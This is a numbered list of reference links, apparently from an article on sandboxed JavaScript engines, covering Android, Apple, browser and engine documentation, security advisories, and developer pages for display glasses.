1. Android: [JavaScriptEngine guide](https://developer.android.com/develop/ui/views/layout/webapps/jsengine), [API reference](https://developer.android.com/reference/androidx/javascriptengine/JavaScriptSandbox), [releases](https://developer.android.com/jetpack/androidx/releases/javascriptengine), [isolated services](https://developer.android.com/guide/topics/manifest/service-element#isolated), [Google Play policy](https://support.google.com/googleplay/android-developer/answer/9888379).
2. Apple: [App Review Guidelines](https://developer.apple.com/app-store/review/guidelines/), [license agreement](https://developer.apple.com/support/terms/apple-developer-program-license-agreement/), [Enhanced Security helpers](https://developer.apple.com/documentation/xcode/creating-enhanced-security-helper-extensions), [WKWebView process](<https://developer.apple.com/documentation/webkit/wknavigationdelegate/webviewwebcontentprocessdidterminate(_:)>).
3. Browsers: [Chromium process model](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/process_model_and_site_isolation.md), [WebKit preferences](https://github.com/WebKit/WebKit/blob/main/Source/WTF/Scripts/Preferences/UnifiedWebPreferences.yaml), [Firefox bug 961689](https://bugzilla.mozilla.org/show_bug.cgi?id=961689), [Content Security Policy Level 3](https://www.w3.org/TR/CSP3/).
4. Engines: [RUSTSEC-2026-0709](https://rustsec.org/advisories/RUSTSEC-2026-0709.html), [quickjs-ng security policy](https://github.com/quickjs-ng/quickjs/blob/master/SECURITY.md), [wasmi advisory](https://github.com/wasmi-labs/wasmi/security/advisories/GHSA-g4v2-cjqp-rfmq).
5. Glasses: [Meta display overview](https://wearables.developer.meta.com/docs/develop/dat/display-overview/), [Android XR first activity](https://developer.android.com/develop/xr/jetpack-xr-sdk/glasses/first-activity).
